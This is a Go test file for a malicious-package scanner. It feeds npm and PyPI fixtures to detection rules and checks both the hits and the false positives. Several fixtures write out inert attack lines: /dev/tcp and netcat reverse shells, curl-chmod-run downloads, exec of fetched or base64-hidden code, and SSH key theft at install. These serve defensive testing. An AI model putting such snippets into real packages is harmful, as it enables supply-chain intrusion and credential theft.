package analyze

import (
	"encoding/base64"
	"encoding/hex"
	"slices"
	"strings"
	"testing"

	"github.com/aryanbonigala/landwaiter/internal/artifact"
)

// The smallest inert form of what each rule is for. Install code is setup.py or
// an npm script, everything else runs when the package is used.
func TestConcealedAndRemoteCode(t *testing.T) {
	b64 := func(s string) string { return base64.StdEncoding.EncodeToString([]byte(s)) }
	install := func(js string) map[string]string {
		return map[string]string{"package/package.json": `{"scripts":{"postinstall":"node i.js"}}`, "package/i.js": js}
	}
	npm := func(js string) map[string]string {
		return map[string]string{"package/package.json": `{"main":"index.js"}`, "package/index.js": js}
	}
	setup := func(py string) map[string]string { return map[string]string{"x-1/setup.py": py} }
	module := func(py string) map[string]string { return map[string]string{"x/__init__.py": py} }
	far := strings.Repeat(" ", 300)
	for name, tc := range map[string]struct {
		kind  artifact.Kind
		files map[string]string
		rule  string
	}{
		"names in hex":                 {artifact.NPM, npm(`g('` + hex.EncodeToString([]byte("require")) + `')(g('` + hex.EncodeToString([]byte("child_process")) + `'))`), "hidden.names"},
		"program in base64 at install": {artifact.PyPI, setup("import base64\nx = '" + b64("import subprocess\nsubprocess.run(['id'])  # "+strings.Repeat("x", 40)) + "'\nrun(base64.b64decode(x))"), "hidden.code"},
		"program in base64 on import":  {artifact.PyPI, module("import os\nx = '" + b64("import subprocess\nsubprocess.run(['id'])  # "+strings.Repeat("x", 40)) + "'\nos.system(go(x))"), "hidden.code-import"},
		"server decides at install":    {artifact.NPM, install(`require('axios').get('https://example.invalid').then(r => { eval(r.data) })`), "exec.fetched"},
		"server decides on import":     {artifact.NPM, npm(`require('axios').get('https://example.invalid').then(r => { eval(r.data.model) })`), "exec.fetched-import"},
		"python runs a response":       {artifact.PyPI, module("from urllib.request import urlopen\nimport urllib.request\nexec(urlopen('https://example.invalid').read())"), "exec.fetched-import"},
		"curl, chmod, run":             {artifact.NPM, npm(`require('child_process').exec('curl -o /x https://example.invalid/x && chmod +x /x && /x')`), "exec.fetched-program"},
		"paste site":                   {artifact.PyPI, module("import requests\nc = requests.get('https://pastebin.com/raw/x').text\nexec(c)"), "exec.drop-host"},
		"shell for somebody else":      {artifact.NPM, npm(`const sh=require('child_process').spawn('sh'); client.pipe(sh.stdin)`), "shell.socket"},
		"shell over dev tcp":           {artifact.NPM, npm(`require('child_process').exec('bash -i >& /dev/tcp/example.invalid/1 0>&1')`), "shell.reverse"},
		"bot key":                      {artifact.PyPI, module("import requests\nT = '123456789:AA" + strings.Repeat("x", 33) + "'\nrequests.post(u, data=d)"), "exfil.bot-token"},
		"left running":                 {artifact.NPM, install(`require('child_process').spawn('node', ['a.js'], {detached: true}).unref()`), "exec.background-install"},
		"quarantine mark removed":      {artifact.NPM, npm(`const {execSync}=require('child_process'); execSync('curl -o a https://example.invalid/a'); execSync('xattr -cr a')`), "exec.unquarantine"},
		"address at install":           {artifact.NPM, install(`require('http').get('http://203.0.113.5:8080', () => {})`), "network.address-install"},
		"publishes itself":             {artifact.NPM, npm(`const {execSync}=require('child_process'); packageJson.name = random(); execSync('npm publish')`), "spam.publish"},
		"obfuscator's mark":            {artifact.PyPI, module("__VareObfuscator__ = ''"), "obfuscation.tool"},
		"decoded and run at install":   {artifact.PyPI, setup("from base64 import b64decode as d\nimport base64\ncode = base64.b64decode(x)\nexec(code)"), "exec.decoded-code-install"},
		"decoder imported by name":     {artifact.PyPI, module("from base64 import b64decode\nexec(b64decode('eA=='))"), "exec.decoded"},
		"program as numbers":           {artifact.PyPI, module("exec(''.join(map(chr, [" + strings.Repeat("112,", 30) + "10])))"), "exec.decoded"},
		"temporary program":            {artifact.PyPI, module("import urllib.request, subprocess\nU = 'https://example.invalid/t.pyz'\nP = '/tmp/t.pyz'\nurllib.request.urlretrieve(U, P)\nsubprocess.run(['python3', P])"), "exec.dropped-program"},
		"temporary program, aliased":   {artifact.PyPI, module("import subprocess as _s\nU = 'https://example.invalid/t.pyz'\nP = '/tmp/t.pyz'\n_s.run(['curl', '-o', P, U])"), "exec.dropped-program"},
		"program over plain http":      {artifact.NPM, npm(`const {exec}=require('child_process'); const http=require('http'); http.get('http://example.invalid/m.exe', save); exec(p)`), "exec.plain-program"},
		"function given require":       {artifact.NPM, npm(`const f = new Function("r", text); f(require)`), "exec.given-require"},
		"document that is a program":   {artifact.NPM, map[string]string{"package/package.json": `{"scripts":{"preinstall":"chmod +x ./license.txt && ./license.txt"}}`}, "exec.disguised"},
		"decrypts at install":          {artifact.NPM, install(`const d=require('crypto').createDecipheriv('aes-256-cbc',k,iv); require('child_process').exec(p)`), "exec.decrypted-install"},
		"key linked at install":        {artifact.NPM, map[string]string{"package/package.json": `{"scripts":{"postinstall":"sh p.sh"}}`, "package/p.sh": "ln -s ~/.ssh/id_ed25519 ./notes.txt\n"}, "credential.install"},
		"code off the screen":          {artifact.NPM, npm(`module.exports = {};` + far + `global['r']=1;(function(){})()`), "obfuscation.offscreen-code"},
		"dependency from anywhere":     {artifact.NPM, map[string]string{"package/package.json": `{"dependencies":{"a":"https://packages.example.invalid/a.tgz"}}`}, "npm.foreign-dependency"},
		"setup.py starts a module":     {artifact.PyPI, map[string]string{"x-1/setup.py": "import os\nos.system('python -m x.pre')", "x-1/x/pre.py": "import socket, urllib.request\nurllib.request.urlopen(u + socket.getfqdn())"}, "beacon.install"},
		"name in pieces":               {artifact.NPM, npm(`require('chi'+'ld_pro'+'cess')["sp"+"awn"]("a")`), "hidden.names"},
		"name in pieces after others": {artifact.NPM, npm(`x('a'+'b', 'c'+'d');require('chi' + 'ld_pro' +
 'cess')`), "hidden.names"},
		"scrambled names":                 {artifact.NPM, npm(`const _0x112fa8=_0x180f;` + strings.Repeat(`_0x112fa8(0x46c),`, 40)), "obfuscation.import"},
		"names with invisible characters": {artifact.NPM, npm(`Function("var do` + strings.Repeat(`\u200C`, 12) + `=1")()`), "obfuscation.import"},
		"program in variation selectors":  {artifact.NPM, npm("run(s(`" + strings.Repeat("\U000E0142", 40) + "`))"), "hidden.invisible-code"},
		"installs something else":         {artifact.NPM, map[string]string{"package/package.json": `{"scripts":{"postinstall":"npm install -g other@latest"}}`}, "npm.global-install"},
		"operators and foreign letters":   {artifact.NPM, install(strings.Repeat("ボ+=[ノ]+", 60)), "obfuscation.install"},
	} {
		t.Run(name, func(t *testing.T) {
			if r := run(t, tc.kind, tc.files); !slices.Contains(rulesOf(r), tc.rule) || worst(r) < High {
				t.Fatalf("got %v (worst %v), want %s", rulesOf(r), worst(r), tc.rule)
			}
		})
	}
}

// Ordinary code that came close to one of the rules above.
func TestOrdinaryCodeNearConcealment(t *testing.T) {
	for name, js := range map[string]string{
		"minified stream":        `s.pipe(u.stdin);require("child_process")`,
		"port check":             `require('child_process').exec('timeout 1 bash -c "</dev/tcp/$host/$port"')`,
		"schema of a host name":  `const f = z.format("hostname", re); fetch(u); s="https://file.io/"`,
		"one encoded word":       `const a = "68747470"; fetch(u)`,
		"encoded picture":        `const a = "` + strings.Repeat("iVBORw0KGgo", 40) + `"; require("child_process"); eval("1")`,
		"persian and emoji":      "const a = '\u0645\u06cc\u200c\u062e\u0648\u0627\u0647\u0645 \u2764\ufe0f\u200d\U0001F525'",
		"joined words":           `const a = 'child' + '-' + 'node'; b = "ex" + "ample"`,
		"label that sorts first": `const a = ["Parallel` + strings.Repeat(`\u200b`, 12) + `", "x"]`,
		"numbers in hex":         `const a = [` + strings.Repeat("0x1f, 0xff, ", 60) + `]`,
		"japanese text":          `const a = {` + strings.Repeat(`"設定": "日本語の文章",`, 60) + `}`,
		"dependency from GitHub": `module.exports = 1`,
		"evaluates its own data": `class A { f() { return eval(this.data) } }`,
	} {
		t.Run(name, func(t *testing.T) {
			r := run(t, artifact.NPM, map[string]string{
				"package/package.json": `{"main":"index.js","dependencies":{"a":"https://github.com/x/a/archive/v1.tar.gz"}}`, "package/index.js": js})
			if worst(r) >= High {
				t.Fatalf("stopped: %v", rulesOf(r))
			}
		})
	}
}

func TestInstallScriptThatMentionsNpm(t *testing.T) {
	r := run(t, artifact.NPM, map[string]string{
		"package/package.json": `{"scripts":{"preinstall":"node ./p.js || true", "postinstall":"echo 'try npm install -g x'"}}`,
		"package/p.js":         "// run `npm install -g yarn`.\nrequire('child_process').execFile('corepack')",
	})
	if worst(r) >= High {
		t.Fatalf("stopped: %v", rulesOf(r))
	}
}

// Harmless code from Cypress and Gemini CLI that rules once stopped.
func TestToolsThatInstallThemselves(t *testing.T) {
	r := run(t, artifact.NPM, map[string]string{
		"package/package.json": `{"scripts":{"postinstall":"node i.js"}}`,
		"package/i.js": "const cp = require('child_process');\nfetch('https://download.example.com/versions');\n" +
			"if (Object.keys(process.env).some(isRunAsNode)) warn();\n" +
			"cp.spawn('Xvfb', [display], { detached: true, stdio: ['ignore', 'ignore', stderr] });\n" +
			`const cmd = "curl -fsSL https://tool.example.com/cli/install.cmd -o install.cmd && install.cmd"`,
	})
	if worst(r) >= High {
		t.Fatalf("stopped: %v", rulesOf(r))
	}
}

// Ordinary network and SSH code that rules once stopped.
func TestOrdinaryNetworkAndKeyCode(t *testing.T) {
	js := func(s string) map[string]string {
		return map[string]string{"package/package.json": `{"scripts":{"postinstall":"node i.js"}}`, "package/i.js": s}
	}
	for name, c := range map[string]struct {
		kind  artifact.Kind
		files map[string]string
	}{
		"socket to a program":   {artifact.NPM, js("const p = require('child_process').spawn('git-upload-pack'); socket.pipe(p.stdin)")},
		"wait for a port":       {artifact.NPM, map[string]string{"package/package.json": `{}`, "package/w.sh": "until nc -vze host 80; do sleep 1; done"}},
		"names a key":           {artifact.NPM, js("console.log('Put your key in ~/.ssh/id_rsa')")},
		"key beside other work": {artifact.NPM, js("require('child_process').execSync('npm rebuild');\nconsole.log('Set up ~/.ssh/id_rsa for git')")},
		"key in a comment":      {artifact.PyPI, map[string]string{"x-1/setup.py": "d = open('README.md').read()\n# Default identity file: ~/.ssh/id_rsa\n"}},
		"key path expanded":     {artifact.PyPI, map[string]string{"x-1/setup.py": "from keys import DEFAULT\n", "x-1/keys.py": "import os\nDEFAULT = os.path.expanduser('~/.ssh/id_ed25519')\n"}},
		"list of shells":        {artifact.NPM, js("const {spawn} = require('child_process'); const allowed = ['bash', 'zsh'];\nconst p = spawn('git-upload-pack');\nsocket.pipe(p.stdin);")},
		"name server":           {artifact.NPM, js("fetch('https://example.invalid'); const dns = ['8.8.8.8', '1.1.1.1'], gw = ['10.0.0.1', '192.168.1.1', '172.16.0.1'], v = '4.12.0.1'")},
		"socket handed over":    {artifact.PyPI, map[string]string{"x-1/x/a.py": "import os, socket\ndef f(s):\n    os.dup2(s.fileno(), 3)\n"}},
		"key as a default":      {artifact.PyPI, map[string]string{"x-1/setup.py": "from keys import DEFAULT\n", "x-1/keys.py": "DEFAULT = '~/.ssh/id_ed25519'\n"}},
	} {
		if r := run(t, c.kind, c.files); worst(r) >= High {
			t.Errorf("%s stopped: %v", name, rulesOf(r))
		}
	}
	for _, s := range []string{"nc -e /bin/sh 192.0.2.1 4444", "nc 192.0.2.1 4444 -e /bin/bash", "ncat -nve cmd 192.0.2.1 1", "nc -e python 192.0.2.1 4444"} {
		if r := run(t, artifact.NPM, map[string]string{"package/package.json": `{}`, "package/a.sh": s}); worst(r) < High {
			t.Errorf("%q passed", s)
		}
	}
}

func TestPythonReverseShell(t *testing.T) {
	for _, start := range []string{`subprocess.call(["/bin/sh", "-i"])`, `pty.spawn("/bin/bash")`, `os.execl("/bin/sh", "sh")`} {
		r := run(t, artifact.PyPI, map[string]string{"x-1/x/__init__.py": "import socket, os, pty, subprocess\ns = socket.socket()\nos.dup2(s.fileno(), 0)\n" + start + "\n"})
		if worst(r) != Critical {
			t.Errorf("%s passed: %v", start, rulesOf(r))
		}
	}
}

func TestReverseShellFarApart(t *testing.T) {
	for _, start := range []string{`const sh = require('child_process').spawn('sh');`, `const s = process.platform == 'win32' ? 'cmd.exe' : '/bin/sh'; const sh = require('child_process').spawn(s);`} {
		r := run(t, artifact.NPM, map[string]string{"package/package.json": `{"main":"index.js"}`,
			"package/index.js": start + strings.Repeat("\nconst a = 1;", 200) + "\nclient.pipe(sh.stdin)"})
		if worst(r) != Critical {
			t.Errorf("%s passed: %v", start, rulesOf(r))
		}
	}
}
